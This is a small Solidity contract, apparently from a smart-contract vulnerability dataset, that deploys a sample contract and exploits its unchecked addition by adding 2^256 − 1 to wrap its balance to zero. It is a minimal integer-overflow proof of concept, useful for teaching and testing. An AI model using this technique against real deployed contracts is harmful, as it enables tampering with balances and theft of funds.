pragma solidity ^0.4.24;

import "../dataset/arithmetic/overflow_simple_add.sol";

contract Overflow_Add_Attack {
    Overflow_Add public victim;

    constructor() public {
        victim = new Overflow_Add();
    }

    function attack() public {
        // balance starts at 1; add (2^256 - 1) to overflow back to 0
        victim.add(uint256(0) - 1);
    }

    function victimBalance() public view returns (uint256) {
        return victim.balance();
    }
}
